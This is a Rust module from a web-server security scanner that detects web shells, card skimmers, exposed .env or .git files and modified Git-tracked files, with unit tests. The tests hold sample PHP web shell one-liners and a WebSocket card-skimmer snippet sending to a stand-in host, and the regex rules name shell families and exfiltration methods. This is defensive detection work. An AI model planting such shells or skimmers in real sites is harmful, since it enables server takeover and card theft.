//! Web code in general: webshell/skimmer patterns in unverified
//! files, exposed files (.env, .git, dumps), git status,
//! detection of other shop systems.
//!
//! Note: this file contains detection patterns for webshells and is
//! flagged as malware by virus scanners (Defender: Perhetshell).
//! Develop only with an AV exclusion for the project directory; in the product
//! the signatures move into signed rule files (main plan 27).

use std::collections::HashSet;
use std::sync::OnceLock;

use regex::bytes::Regex;

use crate::{Category, Ctx, Severity};

struct Rule {
    name: &'static str,
    re: Regex,
    php: bool,
    js: bool,
    strong: bool,
}

fn rules() -> &'static [Rule] {
    static R: OnceLock<Vec<Rule>> = OnceLock::new();
    R.get_or_init(|| {
        // lazy-DFA cache per pattern capped at 256 KiB (default 2 MiB): after one check run the 23 caches stayed resident
        // (about 8 MB); on very large minified files the cap costs time, not results
        let r = |name, pat: &str, php, js, strong| Rule {
            name,
            re: regex::bytes::RegexBuilder::new(pat).dfa_size_limit(256 * 1024).build().expect(name),
            php,
            js,
            strong,
        };
        vec![
            r("eval_decode", r"(?i)\b(?:eval|assert)\s*\(\s*(?:@\s*)?(?:base64_decode|gzinflate|gzuncompress|gzdecode|str_rot13|strrev|hex2bin|rawurldecode|convert_uudecode)\s*\(", true, false, true),
            r("exec_userinput", r"(?i)\b(?:system|shell_exec|passthru|exec|popen|proc_open|pcntl_exec|assert|eval)\s*\(\s*(?:@\s*)?\$_(?:POST|GET|REQUEST|COOKIE|SERVER)", true, false, true),
            r("varfunc_userinput", r"\$_(?:POST|GET|REQUEST|COOKIE)\s*\[[^\]]{1,40}\]\s*\(", true, false, true),
            // /e modifier alone: legacy code (removed in PHP 7, no effect there) – weak; strong only together with request
            // input or decoding nearby (seen with an old input filter class)
            r("preg_e", r#"(?i)preg_replace\s*\(\s*['"].{1,200}/[a-zA-Z]*e[a-zA-Z]*['"]\s*,"#, true, false, false),
            r("preg_e_input", r#"(?is)preg_replace\s*\(\s*['"].{1,200}/[a-zA-Z]*e[a-zA-Z]*['"]\s*,.{0,300}(?:\$_(?:GET|POST|REQUEST|COOKIE|SERVER)|base64_decode|gzinflate|str_rot13)"#, true, false, true),
            // "FilesMan" only as a whole word: Next.js bundles contain "serverFilesManifest"
            r("known_shell", r"(?i)FilesMan\b|WSO\s?(?:shell|[0-9]\.[0-9])|b374k|c99shell|r57shell|IndoXploit|alfa\s?(?:shell|team)|0byt3m1n1|p0wny|weevely", true, true, true),
            r("create_function", r"(?i)\bcreate_function\s*\(", true, false, false),
            r("hex_escaped", r"(?i)(?:\\x[0-9a-f]{2}){24,}", true, true, false),
            r("long_base64", r"[A-Za-z0-9+/]{3000,}={0,2}", true, false, false),
            r("chr_chain", r"(?i)(?:chr\(\s*\d+\s*\)\s*\.\s*){12,}", true, false, false),
            r("upload_write", r"(?i)move_uploaded_file\s*\(\s*\$_FILES.{0,200}\$_(?:POST|GET|REQUEST)", true, false, false),
            r("skimmer_exfil", r"(?is)(?:new\s+WebSocket|navigator\.sendBeacon|new\s+Image\s*\(\s*\)\s*\.src|fetch\s*\().{0,400}(?:cc_?num|card_?number|cardnumber|cvv|cvc|billing\[|payment\[)", false, true, true),
            // skimmer (stage C1): collect checkout fields and send them to a foreign address
            r("skimmer_form_harvest", r"(?is)(?:checkout|onestepcheckout|onepage|payment|billing).{0,300}(?:XMLHttpRequest|sendBeacon|new\s+WebSocket|\.src\s*=|fetch\s*\().{0,300}['\x22]https?://", false, true, true),
            // injected payment form (fake iframe/form)
            r("skimmer_fake_form", r"(?is)document\.createElement\s*\(\s*['\x22](?:iframe|form)['\x22]\s*\).{0,400}(?:card|cc_?num|cvv|expir|payment)", false, true, false),
            // caching card data (before sending)
            r("skimmer_storage", r"(?i)localStorage\.setItem\s*\([^)]{0,80}(?:cc_?num|card_?num|cvv|cvc)", false, true, true),
            // skimmer, page or form scraper (Magecart variants that do not name card fields): the whole page text, the forms or
            // the cookies are encoded and sent to an absolute address through an image, beacon, fetch or XHR
            r("skimmer_page_harvest", r"(?is)(?:new\s+Image\s*\(\s*\)\s*\.src|navigator\.sendBeacon|XMLHttpRequest|fetch\s*\()[^;]{0,200}https?://[^;]{0,200}(?:btoa|encodeURIComponent|escape)\s*\(\s*document\.(?:body|forms|cookie)", false, true, true),
            // PHP reads payment fields and writes/sends them away
            r("php_cc_capture", r"(?is)\$_(?:POST|REQUEST)\s*\[\s*['\x22](?:payment|cc_?number|card_?number|cc_?cid|cvv|billing)[^\]]{0,40}\].{0,400}(?:file_put_contents|fwrite|mail\s*\(|curl_exec|fsockopen|file_get_contents\s*\(\s*['\x22]https?://)", true, false, true),
            r("js_atob_blob", r#"atob\s*\(\s*['"][A-Za-z0-9+/=]{400,}"#, false, true, false),
            r("js_packer", r"eval\s*\(\s*function\s*\(\s*p\s*,\s*a\s*,\s*c\s*,\s*k\s*,\s*e\s*,\s*[dr]\s*\)", false, true, false),
            r("js_fromcharcode", r"String\.fromCharCode\s*\((?:\s*\d+\s*,){60,}", false, true, false),
        ]
    })
}

fn kind(path: &str) -> (bool, bool) {
    let l = path.to_ascii_lowercase();
    let php = [".php", ".phtml", ".phar", ".php5", ".php7", ".pht", ".inc"].iter().any(|e| l.ends_with(e));
    let js = l.ends_with(".js") || l.ends_with(".html") || l.ends_with(".htm") || l.ends_with(".twig") || l.ends_with(".tpl") || l.ends_with(".phtml");
    (php, js)
}

/// Pattern check of a file. Returns the names of the matched rules;
/// weak rules only count if at least two match.
pub fn scan_file(path: &str) -> Vec<&'static str> {
    let (php, js) = kind(path);
    if !php && !js {
        return vec![];
    }
    let Ok(Some(data)) = tyrosd_core::content::read_limited(path, 2 * 1024 * 1024) else { return vec![] };
    let mut hits = scan_bytes(&data, php, js);
    // 0.9.19: a static page (guide, documentation) that only names a web shell does not execute anything
    if hits.contains(&"known_shell") && static_page(path, &data) {
        // the weak/strong decision was made with that pattern: decide again without it
        hits = scan_bytes_without(&data, php, js, "known_shell");
    }
    hits
}

/// 0.9.22 (F5): severity of a hit outside the web folders (`web` = false, e.g. a download in /tmp or in a container's
/// overlay /tmp). Nobody serves or runs such a file, so the checkout-skimmer pattern alone (`skimmer_form_harvest`: the
/// words "checkout"/"payment" near a fetch to an address - a documentation page matches it) is only `medium`. Every other
/// hit (PHP tag patterns, eval/decoder, exec of request input, known shells, other skimmer rules ...) stays `high`, and so
/// does a path that looks like a shop (`shop`, `checkout`, `magento`, `woocommerce`, `prestashop`, `opencart`).
pub fn severity_outside_web(path: &str, hits: &[&str]) -> &'static str {
    let l = path.to_ascii_lowercase();
    let shop = ["shop", "checkout", "magento", "woocommerce", "prestashop", "opencart", "shopware", "cart"].iter().any(|k| l.contains(k));
    if !shop && !hits.is_empty() && hits.iter().all(|h| *h == "skimmer_form_harvest") {
        "medium"
    } else {
        "high"
    }
}

/// 0.9.19: `.html`/`.htm` file that cannot run code: no PHP tag in the content, no further executable extension in the
/// name (`x.php.html`: Apache's `AddHandler` runs any name with `.php` in it) and no `.htaccess` in the folder chain that
/// lets the web server run `.html` as PHP (`AddType`/`AddHandler` with php and html/htm). Everything else keeps the
/// full check - the web shell names are only dropped for plain pages.
pub fn static_page(path: &str, data: &[u8]) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path).to_ascii_lowercase();
    if !(name.ends_with(".html") || name.ends_with(".htm")) {
        return false;
    }
    // extra extensions inside the name: any part after the first dot (but the last) that can run code
    const RUN: &[&str] = &["php", "phtml", "phar", "php3", "php4", "php5", "php7", "php8", "pht", "phps", "inc", "cgi", "pl", "py", "sh", "asp", "aspx", "jsp", "shtml", "shtm"];
    let parts: Vec<&str> = name.split('.').collect();
    if parts.len() > 2 && parts[1..parts.len() - 1].iter().any(|p| RUN.contains(p) || p.starts_with("php")) {
        return false;
    }
    let has = |needle: &[u8]| data.windows(needle.len()).any(|w| w.eq_ignore_ascii_case(needle));
    // any `<?` (also the short tag and `<? `) counts as PHP, except the XML declaration of an XHTML page
    let short_tag = data.windows(2).enumerate().any(|(i, w)| w == b"<?" && !xml_declaration(data, i));
    if short_tag || has(b"<script language=\"php\"") || has(b"<script language='php'") {
        return false;
    }
    !htaccess_runs_html_as_php(path)
}

/// `.htaccess` in the folder of the file or up to 6 folders above: handler/type directives that map php to html/htm. In doubt
/// the page is checked in full: an `.htaccess` that is too large, a link, or unreadable counts as "may map".
fn htaccess_runs_html_as_php(path: &str) -> bool {
    let mut dir = std::path::Path::new(path).parent();
    for _ in 0..7 {
        let Some(d) = dir else { break };
        let ht = d.join(".htaccess").to_string_lossy().into_owned();
        if std::fs::symlink_metadata(&ht).is_ok() {
            match tyrosd_core::content::read_limited(&ht, 64 * 1024) {
                Ok(Some(t)) => {
                    if htaccess_maps_html(&String::from_utf8_lossy(&t)) {
                        return true;
                    }
                }
                // too large, link, FIFO, read error: cannot be judged
                _ => return true,
            }
        }
        dir = d.parent();
    }
    false
}

/// Whole file, not line by line (`<FilesMatch "\.html$">` and `SetHandler ...php` stand on different lines): php together with
/// htm/html outside comment lines. Over-cautious on purpose; the cost is a full check of that page.
pub fn htaccess_maps_html(text: &str) -> bool {
    let active: String = text.lines().map(|l| l.trim().to_ascii_lowercase()).filter(|l| !l.starts_with('#')).collect::<Vec<_>>().join("\n");
    // php, but also server side includes (`<!--#exec-->`), CGI and any handler/filter/type mapping: all of them execute content
    active.contains("htm") && ["php", "includes", "execcgi", "cgi", "handler", "outputfilter", "addtype"].iter().any(|k| active.contains(k))
}

/// `<?xml` followed by white space and `version` at `i` is the declaration of an XHTML page; `<?xml_get_error_code(` and
/// the like are code
fn xml_declaration(data: &[u8], i: usize) -> bool {
    let Some(rest) = data.get(i + 2..) else { return false };
    rest.len() >= 5 && rest[..3].eq_ignore_ascii_case(b"xml") && rest[3].is_ascii_whitespace() && {
        let t: Vec<u8> = rest[4..].iter().copied().skip_while(|c| c.is_ascii_whitespace()).take(7).collect();
        t.eq_ignore_ascii_case(b"version")
    }
}

fn scan_bytes_without(data: &[u8], php: bool, js: bool, skip: &str) -> Vec<&'static str> {
    let mut strong = Vec::new();
    let mut weak = Vec::new();
    for r in rules() {
        if r.name != skip && ((php && r.php) || (js && r.js)) && r.re.is_match(data) {
            if r.strong {
                strong.push(r.name)
            } else {
                weak.push(r.name)
            }
        }
    }
    if !strong.is_empty() || weak.len() >= 2 {
        strong.extend(weak);
        strong
    } else {
        vec![]
    }
}

pub fn scan_bytes(data: &[u8], php: bool, js: bool) -> Vec<&'static str> {
    scan_bytes_without(data, php, js, "")
}

fn is_strong(name: &str) -> bool {
    rules().iter().any(|r| r.name == name && r.strong)
}

/// At least one of the matched rules is a strong one (cache folders, V4-01: weak pairs are noise in generated code)
pub fn any_strong(hits: &[&str]) -> bool {
    hits.iter().any(|h| is_strong(h))
}

const SKIP_DIRS: &[&str] = &["node_modules", ".git", ".cache"];

/// 0.9.15 (V4-01): folders named `cache` (Symfony/Shopware `var/cache`, `wp-content/cache` …) are no longer skipped – a
/// backdoor there is loaded on every request. Only PHP files, only strong patterns, at most this many per webroot (a
/// Shopware cache holds tens of thousands of generated files).
const CACHE_SCAN_MAX: usize = 20_000;

fn in_cache_dir(rel: &std::path::Path) -> bool {
    rel.parent().is_some_and(|d| d.components().any(|c| c.as_os_str() == "cache"))
}

/// Root of the Nextcloud installation containing `path` (has `version.php`, `occ` and `core/signature.json` or `apps/`)
fn nextcloud_root(path: &str) -> Option<std::path::PathBuf> {
    std::path::Path::new(path).ancestors().skip(1).take(12).find(|a| {
        a.join("version.php").is_file() && a.join("occ").is_file() && (a.join("core/signature.json").is_file() || a.join("apps").is_dir())
    }).map(|a| a.to_path_buf())
}

/// signature.json path → (relative path → SHA-512 hex)
type NcCache = std::collections::HashMap<String, Option<std::collections::HashMap<String, String>>>;

/// Nextcloud ships `appinfo/signature.json` per app and `core/signature.json` for the core, each with the SHA-512
/// of every file (path relative to the app or Nextcloud root). Returns the signature list name when `path` is listed
/// there with exactly its current hash.
fn nextcloud_signed(cache: &mut NcCache, path: &str) -> Option<String> {
    use sha2::{Digest, Sha512};
    let p = std::path::Path::new(path);
    // candidates: the nearest app directory (…/apps/<app>/ or …/apps-extra/<app>/) and the Nextcloud root (core)
    let mut candidates: Vec<(std::path::PathBuf, std::path::PathBuf)> = Vec::new();
    for anc in p.ancestors().skip(1) {
        let sig = anc.join("appinfo/signature.json");
        if sig.is_file() {
            candidates.push((sig, anc.to_path_buf()));
            break;
        }
        if anc.join("core/signature.json").is_file() && anc.join("version.php").is_file() {
            candidates.push((anc.join("core/signature.json"), anc.to_path_buf()));
            break;
        }
    }
    for (sig, base) in candidates {
        let key = sig.to_string_lossy().into_owned();
        let list = cache.entry(key.clone()).or_insert_with(|| {
            let meta = std::fs::symlink_metadata(&sig).ok()?;
            if !meta.is_file() || meta.len() > 32 << 20 {
                return None;
            }
            let v: serde_json::Value = serde_json::from_slice(&std::fs::read(&sig).ok()?).ok()?;
            let map = v.get("hashes")?.as_object()?;
            Some(map.iter().filter_map(|(k, h)| h.as_str().map(|h| (k.clone(), h.to_ascii_lowercase()))).collect())
        });
        let Some(list) = list else { continue };
        let rel = p.strip_prefix(&base).ok()?.to_string_lossy().into_owned();
        let want = list.get(&rel)?;
        let data = std::fs::read(p).ok()?;
        let got = Sha512::digest(&data).iter().map(|b| format!("{b:02x}")).collect::<String>();
        if &got == want {
            return Some(key);
        }
    }
    None
}

pub fn check(ctx: &mut Ctx) {
    let reported: HashSet<String> = ctx.report.findings.iter().filter_map(|f| f.path.clone()).collect();
    let mut scanned = 0usize;
    let mut hits_total = 0usize;
    let webroots = ctx.cfg.webroots.clone();
    let mut nc_cache: NcCache = Default::default();
    let mut cache_scanned = 0usize;
    let mut cache_skipped = 0usize;
    for w in &webroots {
        detect_apps(ctx, w);
        let mut cache_budget = CACHE_SCAN_MAX;
        let mut it = walkdir::WalkDir::new(w).follow_links(false).into_iter();
        while let Some(Ok(e)) = it.next() {
            let p = e.path().to_string_lossy().into_owned();
            if e.file_type().is_dir() {
                let n = e.file_name().to_string_lossy();
                if SKIP_DIRS.contains(&n.as_ref()) {
                    if n == ".git" {
                        exposed_git(ctx, &p);
                    }
                    it.skip_current_dir();
                }
                continue;
            }
            if !e.file_type().is_file() {
                continue;
            }
            exposed_file(ctx, &p, e.depth());
            if ctx.verified.contains(&p) || reported.contains(&p) {
                continue;
            }
            let (php, js) = kind(&p);
            if !php && !js {
                continue;
            }
            let cache = in_cache_dir(e.path().strip_prefix(w).unwrap_or(e.path()));
            if cache {
                if !php {
                    continue;
                }
                if cache_budget == 0 {
                    cache_skipped += 1;
                    continue;
                }
                cache_budget -= 1;
                cache_scanned += 1;
            }
            scanned += 1;
            let hits = scan_file(&p);
            if cache && !any_strong(&hits) {
                continue;
            }
            if cache {
                hits_total += 1;
                ctx.add(Severity::High, Category::Web, "web_pattern", "Suspicious PHP code in a cache folder (web shell pattern)", Some(p),
                    Some(format!("Pattern: {} – generated cache code is loaded on every request; a backdoor there survives a cleanup of the code folders", hits.join(", "))));
                continue;
            }
            if !hits.is_empty() {
                hits_total += 1;
                // 0.9.19: the title follows the pattern, not only the file type (a known web shell name in an .html file is no
                // skimmer pattern)
                let title = if js && !php && !hits.contains(&"known_shell") { "Suspicious JavaScript code (skimmer pattern)" } else { "Suspicious PHP code (web shell pattern)" };
                // Nextcloud lists every shipped file of core and apps with its SHA-512 in a signature.json:
                // a file matching that list is an original bundle – information only (the list itself is not
                // verified against Nextcloud's certificate here, so the finding stays visible)
                if let Some(list) = nextcloud_signed(&mut nc_cache, &p) {
                    ctx.add(Severity::Info, Category::Web, "web_pattern", title, Some(p),
                        Some(format!("Pattern: {} – file matches the Nextcloud signature list ({list})", hits.join(", "))));
                    continue;
                }
                // Nextcloud has no checkout: card-skimmer patterns in its (often minified) app bundles are noise; web shell
                // patterns still count (seen with the @nextcloud/dialogs FilePicker bundle)
                if hits.iter().all(|h| h.starts_with("skimmer_")) {
                    if let Some(root) = nextcloud_root(&p) {
                        ctx.add(Severity::Info, Category::Web, "web_pattern", title, Some(p),
                            Some(format!("Pattern: {} – inside a Nextcloud installation ({}) without a checkout", hits.join(", "), root.display())));
                        continue;
                    }
                }
                let sev = if hits.iter().any(|h| is_strong(h)) { Severity::High } else { Severity::Medium };
                ctx.add(sev, Category::Web, "web_pattern", title, Some(p), Some(format!("Pattern: {}", hits.join(", "))));
            }
        }
        // No `git status` as root (critical: git runs commands from the repository
        // configuration) – instead the index is read directly (`gitindex`, without the git program)
        git_check(ctx, w);
    }
    ctx.stat("web_files_pattern_scanned", scanned);
    ctx.stat("web_cache_php_scanned", cache_scanned);
    if cache_skipped > 0 {
        ctx.stat("web_cache_php_skipped", cache_skipped);
    }
    ctx.stat("web_files_pattern_hits", hits_total);
}

fn detect_apps(ctx: &mut Ctx, w: &str) {
    for e in walkdir::WalkDir::new(w).max_depth(3).follow_links(false).into_iter().flatten() {
        let p = e.path();
        if p.join("vendor/shopware/core").is_dir() || p.join("vendor/shopware/platform").is_dir() {
            ctx.report.notes.push(format!("Shopware detected in {}: reference comparison (Composer) not yet available, pattern scan only so far", p.display()));
        }
        if p.join("app/etc/env.php").is_file() && p.join("bin/magento").is_file() {
            ctx.report.notes.push(format!("Magento detected in {}: reference comparison not yet available, pattern scan only so far", p.display()));
        }
    }
}

fn exposed_file(ctx: &mut Ctx, p: &str, depth: usize) {
    if depth > 3 {
        return;
    }
    let name = p.rsplit('/').next().unwrap_or("").to_ascii_lowercase();
    let archive = name.ends_with(".zip") || name.ends_with(".tar.gz") || name.ends_with(".tgz") || name.ends_with(".tar");
    let (sev, why) = if name == ".env" || name.starts_with(".env.") {
        (Severity::Medium, "Environment file with credentials in the web root")
    } else if name.ends_with(".sql") || name.ends_with(".sql.gz") || name.ends_with(".sql.zip") || name.ends_with(".dump") {
        (Severity::High, "Database dump in the web root")
    } else if (name.starts_with("backup") || name.contains("-backup") || name.starts_with("dump")) && archive {
        (Severity::High, "Backup archive in the web root")
    // Adminer/phpMyAdmin: reported by `exposure` as `admin_tool_web` (no double finding)
    } else if name == "phpinfo.php" || name == "info.php" {
        (Severity::Medium, "phpinfo file in the web root")
    } else if name.ends_with(".php.bak") || name.ends_with(".php.old") || name.ends_with(".php~") || name.ends_with(".php.save") {
        (Severity::Medium, "Backup copy of PHP code (may be served as text)")
    } else {
        return;
    };
    ctx.add(sev, Category::Exposure, "exposed_file", why, Some(p.to_string()), Some("check whether it can be fetched from outside (web server rules)".into()));
}

fn exposed_git(ctx: &mut Ctx, p: &str) {
    ctx.add(Severity::Medium, Category::Exposure, "exposed_git", "Git directory in the web root", Some(p.to_string()),
        Some("Source code/credentials can be fetched if the web server does not block .git".into()));
}

/// Git repositories (up to depth 3 in the webroot): tracked files that differ from the index or are missing.
/// Reads only `.git/index` (see `gitindex`) – no git program, no repository configuration.
fn git_check(ctx: &mut Ctx, w: &str) {
    for e in walkdir::WalkDir::new(w).max_depth(3).follow_links(false).into_iter().flatten() {
        if !(e.file_type().is_dir() && e.file_name() == ".git") {
            continue;
        }
        let Some(repo) = e.path().parent() else { continue };
        // the webroot itself may be a symlink (set by the admin); inside it `gitindex` follows no symlinks
        let repo = std::fs::canonicalize(repo).map(|p| p.to_string_lossy().into_owned()).unwrap_or_else(|_| repo.to_string_lossy().into_owned());
        let st = match crate::gitindex::status(&repo) {
            Ok(s) => s,
            Err(err) => {
                ctx.stat(&format!("git:{repo}"), format!("not checked: {err}"));
                continue;
            }
        };
        let hint = if crate::gitindex::has_content_filters(&repo) {
            " · repository uses filter/line-ending attributes (e.g. Git LFS) – the difference may also come from that"
        } else {
            ""
        };
        for (i, (p, ch)) in st.changes.iter().enumerate() {
            if i >= 50 {
                break;
            }
            let what = match ch {
                crate::gitindex::Change::Modified => "Content changed",
                crate::gitindex::Change::Deleted => "Deleted",
                crate::gitindex::Change::TypeChanged => "File type changed (file/link/folder)",
            };
            ctx.add(Severity::Medium, Category::Web, "git_modified", "File differs from the Git state", Some(format!("{repo}/{p}")),
                Some(format!("{what} compared to the Git index{hint}")));
        }
        let mut s = format!("{} changed/deleted of {} entries", st.changes.len(), st.entries);
        if st.budget_exhausted {
            s.push_str(" (hash budget exhausted, not all files compared)");
        }
        ctx.stat(&format!("git:{repo}"), s);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn nextcloud_signature_list_marks_original_bundles() {
        use sha2::{Digest, Sha512};
        let root = std::env::temp_dir().join(format!("ncsig-{}", std::process::id()));
        let app = root.join("apps/viewer");
        std::fs::create_dir_all(app.join("appinfo")).unwrap();
        std::fs::create_dir_all(app.join("js")).unwrap();
        let js = b"document.querySelectorAll('input').forEach(i => fetch('/x'))";
        std::fs::write(app.join("js/viewer.js"), js).unwrap();
        std::fs::write(app.join("js/evil.js"), b"x").unwrap();
        let h: String = Sha512::digest(js).iter().map(|b| format!("{b:02x}")).collect();
        let sig = serde_json::json!({"hashes": {"js/viewer.js": h, "js/evil.js": "00"}});
        std::fs::write(app.join("appinfo/signature.json"), sig.to_string()).unwrap();
        let mut cache = NcCache::default();
        assert!(nextcloud_signed(&mut cache, &app.join("js/viewer.js").to_string_lossy()).is_some());
        assert!(nextcloud_signed(&mut cache, &app.join("js/evil.js").to_string_lossy()).is_none(), "hash differs");
        std::fs::write(app.join("js/viewer.js"), b"changed").unwrap();
        assert!(nextcloud_signed(&mut cache, &app.join("js/viewer.js").to_string_lossy()).is_none(), "modified file");
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn webshells() {
        assert!(!scan_bytes(b"<?php @eval(base64_decode($_POST['x']));", true, false).is_empty());
        assert!(!scan_bytes(b"<?php system($_GET['cmd']); ?>", true, false).is_empty());
        assert!(!scan_bytes(b"<?php $_REQUEST['a']($_REQUEST['b']);", true, false).is_empty());
        assert!(!scan_bytes(b"<?php /* FilesMan */", true, false).is_empty());
    }
    /// 0.9.15 (V4-01): cache folders are checked – PHP only, strong patterns only
    #[test]
    fn cache_folders_strong_patterns_only() {
        let d = tempfile::tempdir().unwrap();
        let root = d.path().join("shop");
        let cache = root.join("var/cache/prod_x/twig/ab");
        std::fs::create_dir_all(&cache).unwrap();
        std::fs::write(cache.join("shell.php"), "<?php @eval(base64_decode($_POST['x']));").unwrap();
        // generated code with two weak hints (long hex escapes, create_function) – counted outside caches, not inside
        let weak = format!("<?php $a = \"{}\"; $f = create_function('$x', 'return $x;');", "\\x41".repeat(30));
        std::fs::write(cache.join("compiled.php"), &weak).unwrap();
        std::fs::write(cache.join("page.html"), "<script>eval(function(p,a,c,k,e,d){return p})</script>").unwrap();
        std::fs::write(root.join("weak.php"), &weak).unwrap();
        let cfg = crate::CheckConfig { webroots: vec![root.to_string_lossy().into_owned()], ..Default::default() };
        let mut ctx = Ctx { cfg, report: Default::default(), pkgs: crate::pkg::PackageDb::load("/nonexistent-root"), verified: Default::default() };
        check(&mut ctx);
        let mut found: Vec<(String, Severity)> = ctx.report.findings.iter().filter(|f| f.check == "web_pattern")
            .map(|f| (f.path.clone().unwrap_or_default().rsplit('/').next().unwrap_or("").to_string(), f.severity)).collect();
        found.sort_by(|a, b| a.0.cmp(&b.0));
        assert_eq!(found.iter().map(|f| f.0.as_str()).collect::<Vec<_>>(), vec!["shell.php", "weak.php"]);
        assert_eq!(found[0].1, Severity::High);
        assert_eq!(ctx.report.stats.get("web_cache_php_scanned").and_then(|v| v.as_u64()), Some(2));
    }

    #[test]
    fn clean_php() {
        assert!(scan_bytes(b"<?php echo esc_html( get_the_title() ); $x = base64_decode($y);", true, false).is_empty());
        // a single weak rule is not enough
        assert!(scan_bytes(b"<?php $f = create_function('$a', 'return $a;');", true, false).is_empty());
    }
    #[test]
    fn skimmer() {
        let js = b"var s=new WebSocket('wss://x.example');s.send(JSON.stringify({cardnumber:document.forms[0].cardnumber.value}))";
        assert!(!scan_bytes(js, false, true).is_empty());
    }
}

#[cfg(test)]
mod static_page_tests {
    use super::*;

    fn put(dir: &std::path::Path, rel: &str, body: &str) -> String {
        let p = dir.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, body).unwrap();
        p.to_string_lossy().into_owned()
    }

    /// 0.9.19 (real case 16.12.): a guide page that names `b374k` is no finding; the same name in code, in a PHP-tagged .html,
    /// in a double extension or behind an `.htaccess` that runs .html as PHP still is
    #[test]
    fn guide_page_naming_a_web_shell_is_quiet_but_real_shells_stay() {
        let t = tempfile::tempdir().unwrap();
        let d = t.path();
        let text = "<html><body><p>Known families are WSO, b374k, c99shell and FilesMan.</p></body></html>";
        assert!(scan_file(&put(d, "guides/what-is-a-web-shell/index.html", text)).is_empty());
        assert!(scan_file(&put(d, "guides/a.htm", text)).is_empty());
        // real shell code: php file, php tag inside .html, double extensions (Apache AddHandler), uppercase extension
        assert!(scan_file(&put(d, "up/s.php", "<?php /* b374k */ ?>")).contains(&"known_shell"));
        assert!(scan_file(&put(d, "up/s.html", "<?php /* b374k */ ?>")).contains(&"known_shell"));
        assert!(scan_file(&put(d, "up/s2.html", "<? b374k ?><?= $x ?>")).contains(&"known_shell"));
        assert!(scan_file(&put(d, "up/x.php.html", text)).contains(&"known_shell"));
        assert!(scan_file(&put(d, "up/x.PHTML.html", text)).contains(&"known_shell"));
        assert!(scan_file(&put(d, "up/x.phar.htm", text)).contains(&"known_shell"));
        assert!(scan_file(&put(d, "up/x.js", "var x='c99shell';")).contains(&"known_shell"));
        // .htaccess that executes .html as PHP: the page is code
        put(d, "evil/.htaccess", "# test\nAddType application/x-httpd-php .html .htm\n");
        assert!(scan_file(&put(d, "evil/sub/index.html", text)).contains(&"known_shell"));
        put(d, "ok/.htaccess", "# AddType application/x-httpd-php .html\nOptions -Indexes\n");
        assert!(scan_file(&put(d, "ok/index.html", text)).is_empty(), "commented line does not count");
        assert!(htaccess_maps_html("AddHandler application/x-httpd-php .htm") && htaccess_maps_html("SetHandler application/x-httpd-php  html"));
        assert!(!htaccess_maps_html("AddType text/css .css\nAddHandler cgi-script .cgi"));
        // review PoCs: short tag, multi-line handler block, oversized or linked .htaccess
        let sc = "<? system($_REQUEST['c']); /* b374k */ ?>";
        assert!(scan_file(&put(d, "poc/short.html", sc)).contains(&"known_shell"), "short tag is PHP");
        put(d, "poc/blk/.htaccess", "<FilesMatch \"[.]html$\">\n  SetHandler application/x-httpd-php\n</FilesMatch>\n");
        assert!(scan_file(&put(d, "poc/blk/index.html", text)).contains(&"known_shell"), "multi-line block");
        put(d, "poc/big/.htaccess", &format!("{}\nAddType application/x-httpd-php .html\n", "# padding\n".repeat(8000)));
        assert!(scan_file(&put(d, "poc/big/index.html", text)).contains(&"known_shell"), "oversized .htaccess: judge nothing");
        put(d, "poc/real/ht", "AddType application/x-httpd-php .html\n");
        std::fs::create_dir_all(d.join("poc/lnk")).unwrap();
        std::os::unix::fs::symlink(d.join("poc/real/ht"), d.join("poc/lnk/.htaccess")).unwrap();
        assert!(scan_file(&put(d, "poc/lnk/index.html", text)).contains(&"known_shell"), "linked .htaccess");
        // review 2: SSI/CGI mappings without the word php, and code after `<?xml_`
        put(d, "poc/ssi/.htaccess", "Options +Includes\nAddOutputFilter INCLUDES .html\n");
        assert!(scan_file(&put(d, "poc/ssi/index.html", text)).contains(&"known_shell"), "SSI");
        put(d, "poc/cgi/.htaccess", "AddHandler cgi-script .html\n");
        assert!(scan_file(&put(d, "poc/cgi/index.html", text)).contains(&"known_shell"), "CGI");
        assert!(scan_file(&put(d, "poc/xmlfn.html", "<?xml_get_error_code(); system($_GET[0]); /* b374k */ ?>")).contains(&"known_shell"));
        assert!(scan_file(&put(d, "poc/xml2.html", "<?xml\tversion='1.0'?><p>b374k</p>")).is_empty(), "declaration with a tab");
        // an XHTML page with an XML declaration is still a plain page
        assert!(scan_file(&put(d, "poc/x.html", &format!("<?xml version=\"1.0\"?>{text}"))).is_empty());
        // other patterns in a static page still count, and a web shell name does not hide them
        let mixed = "<html><p>b374k</p><script>eval(base64_decode('x'));</script><?php eval(base64_decode($_POST['a']));";
        assert!(!scan_file(&put(d, "m.html", mixed)).is_empty());
    }
}

#[cfg(test)]
mod skimmer_tests {
    use super::*;

    #[test]
    fn preg_e_only_strong_with_input() {
        // legacy filter class: /e with fixed replacement – no finding (single weak pattern)
        let legacy = br#"<?php $s = preg_replace('/&#(\d+);/me', "chr(\1)", $source);"#;
        assert!(scan_bytes(legacy, true, false).is_empty(), "legacy /e");
        let shell = br#"<?php preg_replace('/.*/e', $_POST['c'], '');"#;
        assert!(scan_bytes(shell, true, false).contains(&"preg_e_input"));
    }

    #[test]
    fn filesman_needs_word_end() {
        // Next.js runtime: "serverFilesManifest" is not the FilesMan shell
        let next = b"const {buildManifest:a,serverFilesManifest:y,reactLoadableManifest:p}=h;";
        assert!(!scan_bytes(next, false, true).contains(&"known_shell"), "Next.js");
        let shell = br#"<?php $default_action = 'FilesMan'; @eval($_POST['a']);"#;
        assert!(scan_bytes(shell, true, false).contains(&"known_shell"));
    }

    #[test]
    fn nextcloud_root_found() {
        let root = std::env::temp_dir().join(format!("ncroot-{}", std::process::id()));
        std::fs::create_dir_all(root.join("apps/viewer/js")).unwrap();
        std::fs::write(root.join("version.php"), b"<?php").unwrap();
        std::fs::write(root.join("occ"), b"#!").unwrap();
        let f = root.join("apps/viewer/js/x.js");
        std::fs::write(&f, b"x").unwrap();
        assert_eq!(super::nextcloud_root(&f.to_string_lossy()).as_deref(), Some(root.as_path()));
        assert!(super::nextcloud_root("/var/www/shop/js/x.js").is_none());
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn download_in_tmp_with_only_the_checkout_pattern_is_medium() {
        // evidence (tenant 14, 26.12.2026): curl wrote a documentation page into the overlay /tmp of a container
        let page = b"<html><body>Checkout guide: payment flow. See fetch('https://docs.example.org/api') for the details</body></html>";
